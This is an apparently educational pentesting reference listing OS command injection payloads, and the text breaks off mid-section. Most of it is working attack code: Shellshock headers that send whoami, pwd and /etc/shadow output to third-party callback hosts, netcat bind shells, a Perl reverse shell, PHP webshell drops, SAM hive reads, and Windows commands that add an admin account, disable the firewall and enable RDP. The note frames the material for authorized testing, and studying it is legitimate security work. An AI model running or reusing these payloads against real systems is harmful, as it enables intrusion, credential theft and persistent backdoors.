# Command Injection Payload

The hub for this module's OS command injection payload collection — how to choose a payload for the context you are in, plus the post-execution catalogue: Shellshock, SSI, enumeration, webshell drops, reverse shells, code-injection and template-injection probes.

> [!warning] Authorized use only
> Everything below runs commands on somebody else's server. Several payloads add administrator accounts, disable the firewall, enable RDP, write webshells to the document root, and open listening reverse shells. Use only against systems you own or have explicit written authorization to test, and clean up anything you write. Running these against a system you do not have permission for is a criminal offence in most jurisdictions.

---

## Overview

OS command injection happens when an application passes user-controlled data into a shell. The shell then treats your metacharacters — `;`, `|`, `&`, `` ` ``, `$( )`, newline — as syntax rather than as data, and runs a second command alongside the one the developer intended.

The collection is large enough that it lives across four notes. This one is the entry point and holds everything that comes **after** you have a working injection; the other three each answer one question you must settle first.

| Note | Answers | Use it when |
|---|---|---|
| [[Command-Injection-Separators]] | "Which character breaks out of the command?" | Always first. Covers `;`, `&`, `&&`, `\|`, `\|\|`, newline, `` ` ``, `$( )`, the quote-context probes, argument-terminator prefixes, and the `cmd.exe` / PowerShell differences. |
| [[Command-Injection-Filter-Bypass]] | "The separator works but my command is blocked." | A blocklist or WAF is in the way. Covers quoting, `${IFS}`, `$@`, globs, `${PATH:0:1}`, base64/hex/`rev`, case tricks and the `commix` tamper set. |
| [[Blind-Command-Injection-Payloads]] | "I get no output at all." | Nothing is reflected. Covers time-based ladders, out-of-band DNS and HTTP callbacks, and file-write confirmation. |
| **This note** | "I have execution — now what?" | Enumeration, Shellshock, SSI, webshells, reverse shells, code-injection and SSTI probes, plus Detection and Remediation for the whole class. |

Reach for the collection once [[Generic-Payloads]] has shown that a shell metacharacter changes the response. For the vulnerability itself, see [[OS-Command-Injection]]; for the worked in-band walkthrough, [[OS-Command-Injection-Example]]; for the blind one, [[Blind-OS-Command-Injection-Example]].

> [!note]
> The original course list mixed Unix and Windows payloads under both headings. The grouping here is by *purpose*, and each group notes which platform its entries apply to. Nothing has been removed — the separator, filter-bypass and blind sections now live in the three linked notes above.

### What is in this note

This is a dense reference. Jump rather than read:

| Section | Platform | What it is for |
|---|---|---|
| [Server-Side Includes (SSI) Injection](#server-side-includes-ssi-injection) | Unix / Apache | Stored `<!--#exec-->` directives in server-parsed pages. |
| [Shellshock (CVE-2014-6271)](#shellshock-cve-2014-6271) | Unix / CGI | Execution via a header exported into an environment variable. |
| [Terminal Escape Sequence Injection](#terminal-escape-sequence-injection) | Any | Attacking the administrator reading the logs. |
| [Buffer and Length Probes](#buffer-and-length-probes) | Unix | Crash, truncation and output-length measurement. |
| [Unix Enumeration](#unix-enumeration) | Unix | Identity, files, directories, network, available tooling. |
| [Windows Enumeration](#windows-enumeration) | Windows | `dir`, `systeminfo`, `ipconfig`, `repair\SAM` hive reads. |
| [Windows Persistence and Configuration Change](#windows-persistence-and-configuration-change) | Windows | Account creation, firewall off, RDP on. **Destructive.** |
| [Webshell Drop](#webshell-drop) | Unix / PHP | Turning one-shot execution into a reusable channel. |
| [Reverse Shells and Listeners](#reverse-shells-and-listeners) | Unix | Perl reverse shell, netcat bind shells, listener setup. |
| [PHP Code Injection](#php-code-injection) | PHP | `eval()`/`assert()` sinks: `phpinfo()`, `system()`, `${@print()}`. |
| [Generic `eval()` and `exec()` Injection](#generic-eval-and-exec-injection) | Any | Language-agnostic `eval`/`exec` forms. |
| [Server-Side Template Injection Probes](#server-side-template-injection-probes) | Any | `{{4+4}}` arithmetic tells and the Python sandbox escape. |

---

## How It Works

### Choosing a payload for the context you are in

Work the four questions in order. Each one narrows the payload set, and skipping one is how testers conclude "not vulnerable" on a target that is.

| # | Question | How to settle it | Where the payloads are |
|---|---|---|---|
| 1 | Which separator parses? | Send the bare metacharacter set, one per request, and watch for *any* change — output, error, delay, size. | [[Command-Injection-Separators]] |
| 2 | Am I inside quotes? | The `'`, `'"`, `"`, `"'` probes. If the app errors on a lone quote, you are inside one and must close it. | [[Command-Injection-Separators]] |
| 3 | Can I see output? | `; id` on Unix, `& whoami` on Windows. If nothing comes back, switch to timing and out-of-band. | Below, and [[Blind-Command-Injection-Payloads]] |
| 4 | Is something filtering me? | Compare `; id` against `; c""at /etc/passwd` and `; cat${IFS}/etc/passwd`. If the evasive form works and the plain one does not, it is a blocklist. | [[Command-Injection-Filter-Bypass]] |

Only then does the choice of *what to run* matter, and that is what the rest of this note catalogues.

### Escalate deliberately

Reachability → confirmation → enumeration → persistence. Do not jump straight to a reverse shell; a single `id` in the response is already a critical finding, it is far easier to write up, and it is far less likely to break the target or trigger the client's incident response.

The enumeration step is not optional filler. `which nc`, `which python`, `which curl` decides which of the reverse-shell payloads below will actually work, and running one that cannot succeed is how a clean test turns into a hung worker process and an awkward phone call.

### Sinks that are not the shell

Two whole sections below — PHP code injection and template injection — exist because the same request parameter sometimes reaches an interpreter rather than a shell. The tells are different and worth memorising:

| Tell | Sink | Section |
|---|---|---|
| `; id` returns `uid=…` | `system()`, `passthru()`, backticks | Enumeration, below |
| `phpinfo()` renders a configuration table | `eval()`, `assert()`, `preg_replace` `/e` | PHP Code Injection, below |
| `{{4+4}}` comes back as `8` | Template engine expression evaluation | Template injection, below |
| `() { :;};` in a header executes | Bash exported into an environment variable | Shellshock, below |
| Content rendered from an `.shtml` page executes | `mod_include` | SSI, below |

### Then automate

`commix` is the dedicated tool for this class. Verified on this machine as `v4.1`:

```bash
commix -u 'http://target.lab/ping.php?ip=127.0.0.1' -p ip --batch
```

```bash
# Load a saved request from your proxy, force a technique, get a shell.
commix -r ping.req --level=3 --os-cmd='id'
```

Flags below are taken from this machine's `commix -h` output:

| Flag | Purpose |
|---|---|
| `-u URL, --url=URL` | Target URL. |
| `-r REQUESTFILE` | Load HTTP request from a file. |
| `-d DATA, --data=` | Data string to be sent through POST. |
| `-p TEST_PARAMETER` | Testable parameter(s). |
| `--technique=TECH` | Specify injection technique(s) to use — `c`, `e`, `t`, `f`. |
| `--level=LEVEL` | Level of tests to perform (1-3, Default: 1). |
| `--time-sec=TIMESEC` | Seconds to delay the OS response. |
| `--os-cmd=OS_CMD` | Execute a single operating system command. |
| `--os=OS` | Force back-end operating system (e.g. 'Windows' or 'Unix'). |
| `--shellshock` | The 'shellshock' injection module. |
| `--tamper=TAMPER` | Use given script(s) for tampering injection data. |
| `--list-tampers` | Display list of available tamper scripts. |
| `--file-read=FILE` / `--file-write=FILE` / `--file-upload=FILE` | File access on the target host. |
| `--batch` | Never ask for user input, use the default behaviour. |
| `--skip-waf` | Skip heuristic detection of WAF/IPS protection. |
| `--random-agent` | Use a randomly selected HTTP User-Agent header. |

> [!note] Tooling available here
> `commix` v4.1, `ffuf` 1.5.0-dev, `arjun`, `mitmproxy`, `curl`, `httpie`, `wscat`, `docker`, `python3`, `nc`/`ncat`, `socat`, `perl`, `dig` and `nslookup` are installed on this machine. **Burp Suite is not**, so anywhere a write-up says "send to Intruder" or "use Collaborator", substitute `ffuf` for fuzzing, `mitmproxy` for capture and replay, and a self-hosted listener or `interact.sh` for out-of-band.

> [!warning] Replace every callback host before use
> Many payloads below call back to `135.23.158.130`, `crowdshield.com` and `xerosecurity.com` — the original author's out-of-band test infrastructure — or to `192.0.2.151` for a reverse shell. **These are not your hosts.** As written they send your target's data to third parties. Substitute your own collaborator domain and listener address in every one before sending anything.

---

## Finding It

### Server-Side Includes (SSI) Injection

A distinct injection class that produces the same outcome. If the server parses `.shtml` (or has `Options +Includes` on a directory), an `<!--#exec-->` directive in stored content executes a command when the page is rendered. Try both raw and HTML-entity-encoded forms — the entity forms survive filters that strip `<` and `>` but are decoded before the SSI parser sees them.

```html
&lt;!--#exec%20cmd=&quot;/bin/cat%20/etc/passwd&quot;--&gt;
&lt;!--#exec%20cmd=&quot;/bin/cat%20/etc/shadow&quot;--&gt;
&lt;!--#exec%20cmd=&quot;/usr/bin/id;--&gt;
&lt;!--#exec%20cmd=&quot;/usr/bin/id;--&gt;
<!--#exec cmd="/bin/cat /etc/passwd"-->
<!--#exec cmd="/bin/cat /etc/shadow"-->
<!--#exec cmd="/usr/bin/id;-->
```

Plant these in any field that is later rendered into a server-parsed page — profile names, comments, filenames, log entries. Because the execution is deferred until somebody loads the page, SSI injection is stored and often blind; the confirmation techniques in [[Blind-Command-Injection-Payloads]] apply unchanged.

### Shellshock (CVE-2014-6271)

A distinct vector: the payload does not go into a command argument at all, it goes into an **environment variable**. Vulnerable versions of Bash continued parsing and executing text that followed a function definition in an environment variable's value, so any CGI script that exports a user-controlled header (`User-Agent`, `Referer`, `Cookie`) as an environment variable before invoking Bash executes attacker code.

Verified against the NVD record: CVE-2014-6271 was published **2014-09-24** and describes "GNU Bash through 4.3 processes trailing strings after function definitions in the values of environment variables, which allows remote attackers to execute arbitrary code via a crafted environment", naming the `mod_cgi` and `mod_cgid` modules in the Apache HTTP Server and OpenSSH's `ForceCommand` among the vectors. NVD scores it **CVSS v3.1 9.8 Critical** (`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`) and **CVSS v2.0 10.0** (`AV:N/AC:L/Au:N/C:C/I:C/A:C`). The original patch was incomplete, which is why **CVE-2014-7169** exists for the residual bypass — test for both.

The signature is `() { :;};` followed by the command. Send it in a *header*, not a parameter:

```http
GET /cgi-bin/status.cgi HTTP/1.1
Host: target.lab
User-Agent: () { :;}; /bin/bash -c "id"
```

Detection payloads — a callback proves execution:

```bash
() { :;}; /bin/bash -c "curl http://135.23.158.130/.testing/shellshock.txt?vuln=5"
() { :;}; /bin/bash -c "sleep 1 && echo vulnerable 1"
() { :;}; /bin/bash -c "sleep 3 && echo vulnerable 3"
() { :;}; /bin/bash -c "sleep 6 && echo vulnerable 6"
() { :;}; echo vulnerable 10
() { :;}; curl http://135.23.158.130/.testing/shellshock.txt?vuln=12
() { :;}; wget http://135.23.158.130/.testing/shellshock.txt?vuln=11
() { :;}; /bin/bash -c "sleep 1 && curl http://135.23.158.130/.testing/shellshock.txt?sleep=1&?vuln=6"
() { :;}; /bin/bash -c "sleep 3 && curl http://135.23.158.130/.testing/shellshock.txt?sleep=3&?vuln=7"
() { :;}; /bin/bash -c "sleep 6 && curl http://135.23.158.130/.testing/shellshock.txt?sleep=6&?vuln=8"
() { :;}; /bin/bash -c "sleep 6 && curl http://135.23.158.130/.testing/shellshock.txt?sleep=9&?vuln=9"
() { :;}; /bin/bash -c "wget http://135.23.158.130/.testing/shellshock.txt?vuln=4"
```

Data exfiltration — command output is embedded in the callback query string:

```bash
() { :;}; /bin/bash -c "curl http://135.23.158.130/.testing/shellshock.txt?vuln=16?user=\`whoami\`"
() { :;}; /bin/bash -c "curl http://135.23.158.130/.testing/shellshock.txt?vuln=18?pwd=\`pwd\`"
() { :;}; /bin/bash -c "curl http://135.23.158.130/.testing/shellshock.txt?vuln=20?shadow=\`grep root /etc/shadow\`"
() { :;}; /bin/bash -c "curl http://135.23.158.130/.testing/shellshock.txt?vuln=22?uname=\`uname -a\`"
() { :;}; /bin/bash -c "wget http://135.23.158.130/.testing/shellshock.txt?vuln=17?user=\`whoami\`"
() { :;}; /bin/bash -c "wget http://135.23.158.130/.testing/shellshock.txt?vuln=19?pwd=\`pwd\`"
() { :;}; /bin/bash -c "wget http://135.23.158.130/.testing/shellshock.txt?vuln=21?shadow=\`grep root /etc/shadow\`"
() { :;}; /bin/bash -c "wget http://135.23.158.130/.testing/shellshock.txt?vuln=23?uname=\`uname -a\`"
```

Interactive shell — these open a listener *on the target* and require you to connect back to it:

```bash
() { :;}; /bin/bash -c "curl http://135.23.158.130/.testing/shellshock.txt?vuln=24?shell=\`nc -lvvp 1234 -e /bin/bash\`"
() { :;}; /bin/bash -c "curl http://135.23.158.130/.testing/shellshock.txt?vuln=26?shell=\`nc -lvvp 1236 -e /bin/bash &\`"
() { :;}; /bin/bash -c "wget http://135.23.158.130/.testing/shellshock.txt?vuln=25?shell=\`nc -lvvp 1235 -e /bin/bash\`"
() { :;}; /bin/bash -c "wget http://135.23.158.130/.testing/shellshock.txt?vuln=27?shell=\`nc -lvvp 1237 -e /bin/bash &\`"
```

Perl variant, which emits a valid CGI response so the request does not error out — useful when a broken response would be noticed:

```perl
() { :;};/usr/bin/perl -e 'print \"Content-Type: text/plain\\r\\n\\r\\nXSUCCESS!\";system(\"wget http://135.23.158.130/.testing/shellshock.txt?vuln=13;curl http://135.23.158.130/.testing/shellshock.txt?vuln=15;\");'
```

`commix --shellshock` automates this whole set. Note that a listening `-e /bin/bash` on a routable host is an unauthenticated root shell for anyone who finds it — prefer a reverse connection to a host you control.

### Terminal Escape Sequence Injection

A rarely-tested vector aimed at whoever *reads the logs* rather than at the server. Injected ANSI escape sequences (`\033[2A` moves the cursor up two lines) can overwrite what an administrator sees in a terminal, hiding the real entry or making a pasted line execute.

```bash
\n\033[2curl http://135.23.158.130/.testing/term_escape.txt?vuln=1?user=\`whoami\`
\n\033[2wget http://135.23.158.130/.testing/term_escape.txt?vuln=2?user=\`whoami\`
\necho INJECTX\nexit\n\033[2Acurl https://crowdshield.com/.testing/rce_vuln.txt\n
\necho INJECTX\nexit\n\033[2Asleep 5\n
\necho INJECTX\nexit\n\033[2Awget https://crowdshield.com/.testing/rce_vuln.txt\n
```

Report these as log-injection / log-forging findings even when they do not produce command execution.

### Buffer and Length Probes

Long strings, used to look for a crash, a truncation bug, or a resource-exhaustion condition behind the injection point. They also reveal output-length limits — useful for knowing how much command output you can actually retrieve.

```bash
perl -e 'print "X"x1024'
|| perl -e 'print "X"x16096'
| perl -e 'print "X"x16096'
; perl -e 'print "X"x16096'
& perl -e 'print "X"x16096'
&& perl -e 'print "X"x16096'
perl -e 'print "X"x16384'
; perl -e 'print "X"x2048'
& perl -e 'print "X"x2048'
&& perl -e 'print "X"x2048'
perl -e 'print "X"x2048'
|| perl -e 'print "X"x4096'
| perl -e 'print "X"x4096'
; perl -e 'print "X"x4096'
& perl -e 'print "X"x4096'
&& perl -e 'print "X"x4096'
perl -e 'print "X"x4096'
|| perl -e 'print "X"x8096'
| perl -e 'print "X"x8096'
; perl -e 'print "X"x8096'
&& perl -e 'print "X"x8096'
perl -e 'print "X"x8192'
perl -e 'print "X"x81920'
```

The glob-prefixed variants of these (`test* | perl -e …`) live with the other wildcard techniques in [[Command-Injection-Filter-Bypass]]. The `echo XXXX...` payloads further down serve the same purpose from inside a code-injection sink: a long unique marker in the response confirms execution and shows exactly how much output survives.

---

## Exploitation

### Unix Enumeration

Once execution is confirmed, orient yourself before doing anything else.

Identity and system:

```bash
whoami
| whoami
; whoami
& whoami
&& whoami
$(`whoami`)
uname
;uname;
| uname -a
; uname -a
& uname -a
&& uname -a
uname -a
pwd
| pwd
; pwd
& pwd
&& pwd
```

> [!note]
> The quote-prefixed variants (`' whoami`, `"; whoami`, …) are about escaping a quoted argument rather than about enumeration, and now live under "Closing a quote first" in [[Command-Injection-Separators]].

File reads:

```bash
cat /etc/hosts
cat /etc/passwd
$(`cat /etc/passwd`)
%0Acat%20/etc/passwd
```

Directory listing — start narrow, and note that `ls -laR /` on a large filesystem will hang the request:

```bash
ls
$(`ls`)
| ls -l /
; ls -l /
& ls -l /
&& ls -l /
ls -l /
| ls -laR /etc
; ls -laR /etc
& ls -laR /etc
&& ls -laR /etc
| ls -laR /var/www
; ls -laR /var/www
& ls -laR /var/www
&& ls -laR /var/www
| ls -l /etc/
; ls -l /etc/
& ls -l /etc/
&& ls -l /etc/
ls -l /etc/
ls -lh /etc/
| ls -l /home/*
; ls -l /home/*
& ls -l /home/*
&& ls -l /home/*
ls -l /home/*
*; ls -lhtR /var/www/
| ls -l /tmp
; ls -l /tmp
& ls -l /tmp
&& ls -l /tmp
ls -l /tmp
| ls -l /var/www/*
; ls -l /var/www/*
& ls -l /var/www/*
&& ls -l /var/www/*
ls -l /var/www/*
```

Networking:

```bash
ifconfig
| ifconfig
; ifconfig
& ifconfig
&& ifconfig
netstat
;netstat -a;
| netstat -an
; netstat -an
& netstat -an
&& netstat -an
netstat -an
route
```

Available tooling — the single most useful enumeration step, because it tells you which reverse-shell payload will actually work:

```bash
which curl
which gcc
which nc
which netcat
which perl
which python
which wget
```

A worked exchange, showing the whole orientation step in one request:

```http
GET /ping.php?host=127.0.0.1%3B(id%3Buname%20-a%3Bpwd%3Bwhich%20nc%20python3%20curl%20wget)%202%3E%261 HTTP/1.1
Host: target.lab
Accept: */*
```

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
Content-Length: 273

<pre>PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.
uid=33(www-data) gid=33(www-data) groups=33(www-data)
Linux web01 6.1.0-18-amd64 #1 SMP Debian 6.1.76-1 x86_64 GNU/Linux
/var/www/html
/usr/bin/curl
</pre>
```

`nc`, `python3` and `wget` are absent from that output and `curl` is present — which decides the next step before you send it.

### Windows Enumeration

Directory listing:

```bat
dir
| dir
; dir
$(`dir`)
& dir
&&dir
&& dir
| dir C:\
; dir C:\
& dir C:\
&& dir C:\
dir C:\
| dir C:\Documents and Settings\*
; dir C:\Documents and Settings\*
& dir C:\Documents and Settings\*
&& dir C:\Documents and Settings\*
dir C:\Documents and Settings\*
| dir C:\Users
; dir C:\Users
& dir C:\Users
&& dir C:\Users
dir C:\Users
```

> [!note]
> The `;` and `` `…` `` forms above are inherited from the original list and do **not** separate commands in `cmd.exe`; they are retained because the same input may reach PowerShell, where `;` and `$( )` do work. See the platform table in [[Command-Injection-Separators]] before concluding a Windows target is not vulnerable.

System and network information:

```bat
sysinfo
| sysinfo
; sysinfo
& sysinfo
&& sysinfo
systeminfo
| systeminfo
; systeminfo
& systeminfo
&& systeminfo
ipconfig
| ipconfig /all
; ipconfig /all
& ipconfig /all
&& ipconfig /all
ipconfig /all
| net view
; net view
& net view
&& net view
net view
```

Sensitive file reads. `C:\boot.ini` is a harmless proof file on older systems; the `repair\SAM` and `repair\SYSTEM` copies are backup registry hives that yield local password hashes offline.

```bat
$(`type C:\boot.ini`)
&&type C:\\boot.ini
| type C:\Windows\repair\SAM
; type C:\Windows\repair\SAM
& type C:\Windows\repair\SAM
&& type C:\Windows\repair\SAM
type C:\Windows\repair\SAM
| type C:\Windows\repair\SYSTEM
; type C:\Windows\repair\SYSTEM
& type C:\Windows\repair\SYSTEM
&& type C:\Windows\repair\SYSTEM
type C:\Windows\repair\SYSTEM
| type C:\WINNT\repair\SAM
; type C:\WINNT\repair\SAM
& type C:\WINNT\repair\SAM
&& type C:\WINNT\repair\SAM
type C:\WINNT\repair\SAM
type C:\WINNT\repair\SYSTEM
| type %SYSTEMROOT%\repair\SAM
; type %SYSTEMROOT%\repair\SAM
& type %SYSTEMROOT%\repair\SAM
&& type %SYSTEMROOT%\repair\SAM
type %SYSTEMROOT%\repair\SAM
| type %SYSTEMROOT%\repair\SYSTEM
; type %SYSTEMROOT%\repair\SYSTEM
& type %SYSTEMROOT%\repair\SYSTEM
&& type %SYSTEMROOT%\repair\SYSTEM
type %SYSTEMROOT%\repair\SYSTEM
```

The `%SYSTEMROOT%` forms are the ones to prefer — they work regardless of which drive Windows is installed on.

### Windows Persistence and Configuration Change

> [!warning]
> These payloads **modify the target**. Adding an administrator account, disabling the firewall and enabling RDP are all changes that must be pre-authorised in writing, logged, and reverted at the end of the engagement. Several are indistinguishable from a real intrusion and will trigger a client's incident response.

Account creation and privilege escalation:

```bat
| net user hacker Password1 /ADD
; net user hacker Password1 /ADD
& net user hacker Password1 /ADD
&& net user hacker Password1 /ADD
net user hacker Password1 /ADD
| net localgroup Administrators hacker /ADD
; net localgroup Administrators hacker /ADD
& net localgroup Administrators hacker /ADD
&& net localgroup Administrators hacker /ADD
net localgroup Administrators hacker /ADD
```

Disabling the host firewall:

```bat
| netsh firewall set opmode disable
; netsh firewall set opmode disable
& netsh firewall set opmode disable
&& netsh firewall set opmode disable
netsh firewall set opmode disable
```

Enabling Remote Desktop by clearing `fDenyTSConnections`:

```bat
| reg add "HKLM\System\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f
; reg add "HKLM\System\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f
& reg add "HKLM\System\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f
&& reg add "HKLM\System\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f
reg add "HKLM\System\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f
```

Reversal commands to run at the end of the engagement: `net user hacker /DELETE`, `netsh advfirewall set allprofiles state on`, and the same `reg add` with `/d 1`. Note that `netsh firewall` is the deprecated syntax retained here from the original list; `netsh advfirewall` is the supported form on anything from Windows Vista / Server 2008 onward, so use `netsh advfirewall set allprofiles state off` if the legacy command is rejected.

### Webshell Drop

Writing a small PHP file into the document root converts one-shot command injection into a stable, reusable channel — far more efficient than firing a new injection for every command, and it survives the original parameter being fixed. It is also the permanent cure for blindness: everything in [[Blind-Command-Injection-Payloads]] becomes unnecessary once a shell is on disk.

Command execution webshell (`cmd.php?cmd=id`):

```bash
| echo "<?php system($_GET['cmd'])| ?>" > cmd.php
; echo "<?php system($_GET['cmd']); ?>" > cmd.php
& echo "<?php system($_GET['cmd']); ?>" > cmd.php
&& echo "<?php system($_GET['cmd']); ?>" > cmd.php
echo "<?php system($_GET['cmd']); ?>" > cmd.php
```

Directory-listing shell:

```bash
| echo "<?php system('dir $_GET['dir']')| ?>" > dir.php
; echo "<?php system('dir $_GET['dir']'); ?>" > dir.php
& echo "<?php system('dir $_GET['dir']'); ?>" > dir.php
&& echo "<?php system('dir $_GET['dir']'); ?>" > dir.php
echo "<?php system('dir $_GET['dir']'); ?>" > dir.php
```

Remote file inclusion shell — turns the target into an RFI primitive:

```bash
| echo "<?php include($_GET['page'])| ?>" > rfi.php
; echo "<?php include($_GET['page']); ?>" > rfi.php
& echo "<?php include($_GET['page']); ?>" > rfi.php
&& echo "<?php include($_GET['page']); ?>" > rfi.php
echo "<?php include($_GET['page']); ?>" > rfi.php
```

Stored-XSS drop — writing an HTML/JS payload to disk rather than executing a command:

```bash
;echo%20'<script>alert(1)</script>'
;echo '<script>alert(1)</script>'
echo '<script>alert(1)</script>'// XXXXXXXXXXX
echo '<script src=https://crowdshield.com/.testing/xss.js></script>'// XXXXXXXXXXX
echo '<img src=https://crowdshield.com/.testing/xss.js onload=prompt(2) onerror=alert(3)></img>'// XXXXXXXXXXX
```

Using it:

```http
GET /cmd.php?cmd=id HTTP/1.1
Host: target.lab
```

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
Content-Length: 54

uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

> [!warning]
> A webshell is a live backdoor. Write it to an unguessable filename, record the exact path in your notes, and delete it before the engagement ends. Leaving one behind is a serious professional failure — and other people scan for these.

### Reverse Shells and Listeners

Perl reverse shell, written to disk and then executed. `$i` is the address to connect back to and `$p` is the port — **both must be changed to your own listener**.

```bash
| echo "use Socket;$i="192.0.2.151";$p=443;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">;S");open(STDOUT,">;S");open(STDERR,">;S");exec("/bin/sh -i");};" > rev.pl
; echo "use Socket;$i="192.0.2.151";$p=443;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">;S");open(STDOUT,">;S");open(STDERR,">;S");exec("/bin/sh -i");};" > rev.pl
& echo "use Socket;$i="192.0.2.151";$p=443;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};" > rev.pl
&& echo "use Socket;$i="192.0.2.151";$p=443;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};" > rev.pl
echo "use Socket;$i="192.0.2.151";$p=443;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};" > rev.pl
```

> [!note]
> The `>;S` in the first two lines is a transcription artefact of the original list — the working redirection is `>&S`, as in the last three. Port 443 is chosen deliberately: outbound HTTPS is almost always permitted by egress filtering.

Bind shells — these make the *target* listen, which means anyone who port-scans it gets a shell. Prefer a reverse connection.

```bash
| nc -lvvp 4444 -e /bin/sh|
; nc -lvvp 4444 -e /bin/sh;
& nc -lvvp 4444 -e /bin/sh&
&& nc -lvvp 4444 -e /bin/sh &
nc -lvvp 4444 -e /bin/sh
nc -lvvp 4445 -e /bin/sh &
nc -lvvp 4446 -e /bin/sh|
nc -lvvp 4447 -e /bin/sh;
nc -lvvp 4448 -e /bin/sh&
```

`-e` is only present in some netcat builds (`nc.traditional`, `ncat`); on OpenBSD netcat it does not exist, which is why `which nc` and `which netcat` are in the enumeration list above. `ncat` and `socat` are both installed on this machine and both take an explicit exec flag:

```bash
# Listener side, on a host you control.
ncat -lvnp 443
socat -d -d TCP-LISTEN:443,reuseaddr,fork STDOUT
```

For the full catalogue of reverse-shell one-liners per language, and for upgrading a shell to a full TTY, see Remote-Code-Execution-to-Reverse-shell.

### PHP Code Injection

When the sink is `eval()`, `assert()`, `preg_replace` with the `/e` modifier, or an unserialize gadget rather than `system()`, the payload is PHP source, not a shell command. `phpinfo()` is the ideal confirmation: unmistakable output, no side effects, and it dumps the entire configuration including disabled functions and `open_basedir`.

```php
|| phpinfo()
| phpinfo()
 {${phpinfo()}}
;phpinfo()
;phpinfo();//
';phpinfo();//
{${phpinfo()}}
& phpinfo()
&& phpinfo()
phpinfo()
phpinfo();
:phpversion();
%20{${phpinfo()}}
```

`system()` calls from within a PHP sink:

```php
system('cat /etc/passwd');
<?php system("cat /etc/passwd");?>
system('cat C:\boot.ini');
system('cat config.php');
system('ls')
system('pwd')
system('pwd');
system('whoami')
system('whoami');
;{$_GET["cmd"]}
```

`system()` with a time delay, for blind confirmation:

```php
|| system('sleep 5');
| system('sleep 5');
; system('sleep 5');
& system('sleep 5');
&& system('sleep 5');
system('sleep 5')
system('sleep 5');
<?php system("sleep 10");?>
<?php system("sleep 5");?>
```

`system()` with an out-of-band callback:

```php
|| system('curl https://crowdshield.com/.testing/rce_vuln.txt');
| system('curl https://crowdshield.com/.testing/rce_vuln.txt');
; system('curl https://crowdshield.com/.testing/rce_vuln.txt');
& system('curl https://crowdshield.com/.testing/rce_vuln.txt');
&& system('curl https://crowdshield.com/.testing/rce_vuln.txt');
system('curl https://crowdshield.com/.testing/rce_vuln.txt')
system('curl https://crowdshield.com/.testing/rce_vuln.txt?req=22fd2wdf')
system('curl https://xerosecurity.com/.testing/rce_vuln.txt');
system('wget https://crowdshield.com/.testing/rce_vuln.txt?req=22fd2w23')
system('wget https://xerosecurity.com/.testing/rce_vuln.txt');
<?php system("curl https://crowdshield.com/.testing/rce_vuln.txt?method=phpsystem_get");?>
<?php system("curl https://crowdshield.com/.testing/rce_vuln.txt?req=df2fkjj");?>
<?php system("wget https://crowdshield.com/.testing/rce_vuln.txt?method=phpsystem_get");?>
<?php system("wget https://crowdshield.com/.testing/rce_vuln.txt?req=jdfj2jc");?>
```

The pure-PHP delay forms — `{${sleep(20)}}`, `{${sleep(hexdec(dechex(20)))}}` and their variants — are with the rest of the timing ladder in [[Blind-Command-Injection-Payloads]].

`${@print(...)}` — a compact PHP evaluation primitive that works inside double-quoted string interpolation, so it lands in sinks where a bare function call does not. The MD5 form produces a fixed, greppable hash in the response, which makes automated detection reliable:

```php
;${@print(md5(RCEVulnerable))};
${@print("RCEVulnerable")}
${@print(system($_SERVER['HTTP_USER_AGENT']))}
```

The last one turns the `User-Agent` header into a command channel: set your `User-Agent` to the command you want to run.

Marker payloads with a long unique string, for detecting execution and measuring output truncation:

```php
